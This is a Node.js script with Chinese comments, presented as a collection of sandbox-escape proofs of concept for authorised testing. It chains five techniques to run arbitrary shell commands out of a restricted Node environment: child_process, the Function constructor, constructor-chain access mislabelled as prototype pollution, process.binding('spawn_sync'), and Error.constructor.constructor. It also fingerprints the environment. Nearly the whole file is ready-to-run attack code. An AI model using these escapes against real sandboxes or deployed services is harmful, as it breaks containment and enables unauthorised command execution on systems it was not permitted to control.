#!/usr/bin/env node
/**
 * Node.js 沙箱逃逸 PoC 集合
 * 用途: 在受限 Node.js 环境中实现命令执行
 * 警告: 仅用于授权安全测试
 */

'use strict';

// ============================================================
// 方法1: 通过 require('child_process') 执行命令
// 适用场景: 未禁用 require 的沙箱环境
// ============================================================
function methodChildProcess(cmd) {
    try {
        console.log('[*] 方法1: child_process.execSync');
        const { execSync } = require('child_process');
        const result = execSync(cmd || 'id && hostname', {
            encoding: 'utf-8',
            timeout: 10000
        });
        console.log('[+] 输出:\n' + result);
        return result;
    } catch (e) {
        console.log('[-] 方法1失败: ' + e.message);
        return null;
    }
}

// ============================================================
// 方法2: Function 构造器逃逸
// 利用 Function 构造器绕过某些沙箱对全局作用域的限制
// 原理: new Function() 在非受限环境中仍可访问 require
// ============================================================
function methodFunctionConstructor(cmd) {
    try {
        console.log('[*] 方法2: Function 构造器');
        // 尝试通过 Function 构造器获取 require
        const fn = new Function('return typeof require !== "undefined" ? require : null');
        const _require = fn();
        if (!_require) {
            console.log('[-] 无法获取 require 引用');
            return null;
        }
        const execSync = _require('child_process').execSync;
        const result = execSync(cmd || 'id && hostname', { encoding: 'utf-8' });
        console.log('[+] 输出:\n' + result);
        return result;
    } catch (e) {
        console.log('[-] 方法2失败: ' + e.message);
        return null;
    }
}

// ============================================================
// 方法3: 原型污染链逃逸
// 利用 Object 原型污染影响沙箱内部逻辑，间接实现代码执行
// ============================================================
function methodPrototypePollution(cmd) {
    try {
        console.log('[*] 方法3: 原型污染链');
        // 通过 __proto__ 链注入恶意属性
        // 在某些 JSON.parse 或 merge 漏洞中可触发
        const payload = JSON.parse('{"__proto__": {"shell": true, "input": "' +
            (cmd || 'id') + '"}}');

        // 利用污染后的原型影响后续逻辑
        // 尝试通过 constructor 获取 Function
        const getShell = ({}).constructor.constructor;
        if (getShell) {
            const shellFn = new getShell('return require("child_process").execSync(arguments[0], {encoding:"utf-8"})');
            const result = shellFn(cmd || 'id && hostname');
            console.log('[+] 输出:\n' + result);
            return result;
        }
        console.log('[-] 无法通过原型链获取构造器');
        return null;
    } catch (e) {
        console.log('[-] 方法3失败: ' + e.message);
        return null;
    }
}

// ============================================================
// 方法4: process.binding('spawn_sync')
// 低层 API 绑定，某些沙箱未限制此接口
// ============================================================
function methodProcessBinding(cmd) {
    try {
        console.log('[*] 方法4: process.binding(spawn_sync)');
        // 获取底层 spawn_sync 绑定
        const spawnSync = process.binding('spawn_sync');
        const args = cmd ? ['/bin/sh', '-c', cmd] : ['/bin/sh', '-c', 'id && hostname'];

        const result = spawnSync.spawn({
            file: args[0],
            args: args,
            envPairs: process.env ? Object.entries(process.env).map(
                ([k, v]) => k + '=' + v
            ) : [],
            stdio: [
                { type: 'pipe', readable: true, writable: false },
                { type: 'pipe', readable: false, writable: true },
                { type: 'pipe', readable: false, writable: true }
            ]
        });

        if (result.output && result.output[1]) {
            const output = Buffer.from(result.output[1]).toString('utf-8');
            console.log('[+] 输出:\n' + output);
            return output;
        }
        console.log('[-] 无输出');
        return null;
    } catch (e) {
        console.log('[-] 方法4失败: ' + e.message);
        return null;
    }
}

// ============================================================
// 方法5: V8 引擎层面逃逸 (利用 globalThis)
// 通过 V8 内置对象重构受保护的引用
// ============================================================
function methodV8Global(cmd) {
    try {
        console.log('[*] 方法5: globalThis/V8 逃逸');
        // 尝试从 Error 对象的堆栈信息中提取构造器链
        const err = new Error();
        const constructorChain = err.constructor.constructor;

        // Function 构造器通常是可访问的
        const dynamicFn = constructorChain('cmd',
            'try { return require("child_process").execSync(cmd, {encoding:"utf-8"}); } ' +
            'catch(e) { return "Error: " + e.message; }'
        );

        const result = dynamicFn(cmd || 'id && hostname');
        console.log('[+] 输出:\n' + result);
        return result;
    } catch (e) {
        console.log('[-] 方法5失败: ' + e.message);
        return null;
    }
}

// ============================================================
// 辅助函数: 检测当前沙箱环境
// ============================================================
function detectEnvironment() {
    console.log('=== Node.js 沙箱环境检测 ===');
    console.log('Node 版本: ' + process.version);
    console.log('平台: ' + process.platform);
    console.log('架构: ' + process.arch);
    console.log('PID: ' + process.pid);
    console.log('UID: ' + (typeof process.getuid === 'function' ? process.getuid() : 'N/A'));

    // 检测受限标志
    const checks = {
        'require 可用': typeof require !== 'undefined',
        'process 可用': typeof process !== 'undefined',
        'globalThis 可用': typeof globalThis !== 'undefined',
        'Buffer 可用': typeof Buffer !== 'undefined',
        'child_process 可用': (() => {
            try { require('child_process'); return true; } catch { return false; }
        })(),
        'fs 可用': (() => {
            try { require('fs'); return true; } catch { return false; }
        })()
    };

    for (const [name, available] of Object.entries(checks)) {
        console.log(`  ${name}: ${available ? 'YES' : 'NO (受限)'}`);
    }
    console.log('===========================\n');
    return checks;
}

// ============================================================
// 主函数: 依次尝试所有逃逸方法
// ============================================================
function main() {
    const cmd = process.argv[2] || 'id && hostname && cat /etc/hostname';

    console.log('=== Node.js 沙箱逃逸 PoC ===');
    console.log(`目标命令: ${cmd}\n`);

    const env = detectEnvironment();

    // 按优先级依次尝试各方法
    const methods = [
        { name: 'child_process', fn: methodChildProcess, requires: env['require 可用'] },
        { name: 'Function构造器', fn: methodFunctionConstructor, requires: env['require 可用'] },
        { name: '原型污染链', fn: methodPrototypePollution, requires: true },
        { name: 'process.binding', fn: methodProcessBinding, requires: env['process 可用'] },
        { name: 'V8/globalThis', fn: methodV8Global, requires: env['globalThis 可用'] }
    ];

    for (const method of methods) {
        if (!method.requires) {
            console.log(`[SKIP] ${method.name} - 前置条件不满足\n`);
            continue;
        }
        const result = method.fn(cmd);
        if (result !== null) {
            console.log(`\n[SUCCESS] 通过 ${method.name} 成功逃逸`);
            return 0;
        }
        console.log('');
    }

    console.log('[FAIL] 所有逃逸方法均失败');
    return 1;
}

// 执行
if (require.main === module) {
    process.exit(main());
}

module.exports = {
    methodChildProcess,
    methodFunctionConstructor,
    methodPrototypePollution,
    methodProcessBinding,
    methodV8Global,
    detectEnvironment
};
